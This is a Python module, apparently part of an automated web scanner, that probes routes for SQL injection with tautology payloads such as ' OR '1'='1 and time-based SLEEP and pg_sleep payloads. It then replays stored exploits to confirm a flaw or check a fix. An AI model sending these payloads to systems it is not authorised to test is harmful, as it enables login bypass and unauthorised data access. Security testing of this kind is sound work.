"""SQL injection. Deterministic, three signals (any one counts):
  1. rows: a benign value returns an empty JSON list, the payload returns rows
  2. status: a benign value is rejected (4xx), the payload is accepted (2xx) - login-bypass style
  3. error: the payload makes the server 500 AND the body leaks SQL error text (a bare 500 is not enough)

Exploit specs are plain dicts so they can be stored and replayed later with no LLM.
Every playbook module exposes: NAME, LABEL, PAYLOADS, make_exploit, probe, replay.
"""
import httpx

from .base import ctx_of, send, slower, with_ctx

NAME, LABEL = "sqli", "SQL injection"
BENIGN = "zz-no-such-user-zz"
PAYLOADS = ["' OR '1'='1", "' OR 1=1 --", '" OR "1"="1', "'"]
# blind: needs a database with a sleep function (MySQL SLEEP, Postgres pg_sleep).
# shortcut: SQLite has none, so blind SQLi on SQLite apps is not detected; add boolean-based probes when needed.
TIMED = ["' AND SLEEP(3)-- ", "' OR SLEEP(3)-- ", "1 AND SLEEP(3)", "'; SELECT pg_sleep(3)--", "1; SELECT pg_sleep(3)"]
PAYLOADS += TIMED
DEFAULT_PAYLOAD = PAYLOADS[0]
# SQL-specific only: bare "syntax error" / "unterminated" also appear in shell and JSON parser errors (a false positive seen on a
# command-injection route)
SQL_ERRORS = ("sqlite", "sql syntax", "sqlstate", "sqlalchemy", "psycopg", "mysql", "mariadb", "ora-0", "pg_query", "syntax error at or near",
              "unrecognized token", "unclosed quotation mark", "unterminated quoted string at or near", "near \"", "odbc")


def make_exploit(route="/user", param="name", payload=DEFAULT_PAYLOAD, legit="alice", cfg=None, ctx=None):
    return with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit}, ctx)


def _rows(r):
    try:
        d = r.json()
    except ValueError:
        return None
    if isinstance(d, dict):  # {"result": [...]}, {"data": {"items": [...]}}: count rows in the lists it wraps
        lists = [v for v in d.values() if isinstance(v, list)] + [x for v in d.values() if isinstance(v, dict)
                                                                   for x in v.values() if isinstance(x, list)]
        return sum(len(x) for x in lists) if lists else None
    return len(d) if isinstance(d, list) else None


def _signal(b, a) -> str | None:
    rb, ra = _rows(b), _rows(a)
    if rb == 0 and ra and ra > 0:
        return "rows"
    if 400 <= b.status_code < 500 and 200 <= a.status_code < 300:
        return "status"
    if a.status_code >= 500 and b.status_code < 500 and any(k in a.text.lower() for k in SQL_ERRORS):
        return "error"
    return None


def probe(base: str, route: str, param: str, cfg=None, ctx=None) -> str:
    """Cheap check, no LLM: candidate | clean | skipped."""
    c = ctx or {}
    try:
        b = send(base, route, param, BENIGN, **c)
        if b.status_code >= 500:
            return "skipped"
        for p in PAYLOADS:
            if p in TIMED:
                if slower(base, route, param, BENIGN, p, c):
                    return "candidate"
            elif _signal(b, send(base, route, param, p, **c)):
                return "candidate"
        return "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base: str, exploit: dict, cfg=None) -> dict:
    """exploited=True means the vulnerability is present. legit_ok guards against 'fixes' that break the route."""
    c, r, p = ctx_of(exploit), exploit["route"], exploit["param"]
    if exploit["payload"] in TIMED:
        legit = send(base, r, p, exploit["legit"], **c)
        hit = slower(base, r, p, BENIGN, exploit["payload"], c)
        return {"exploited": hit, "legit_ok": legit.status_code < 400 and len(legit.text) > 0,
                "summary": f"signal={'time' if hit else None}, legit={legit.status_code}"}
    b, a, legit = (send(base, r, p, v, **c) for v in (BENIGN, exploit["payload"], exploit["legit"]))
    sig = _signal(b, a)
    legit_rows = _rows(legit)
    legit_ok = legit.status_code < 400 and (legit_rows > 0 if legit_rows is not None else len(legit.text) > 0)
    return {"exploited": sig is not None, "legit_ok": legit_ok,
            "summary": f"signal={sig}, benign={b.status_code}, payload={a.status_code}, legit={legit.status_code}"}
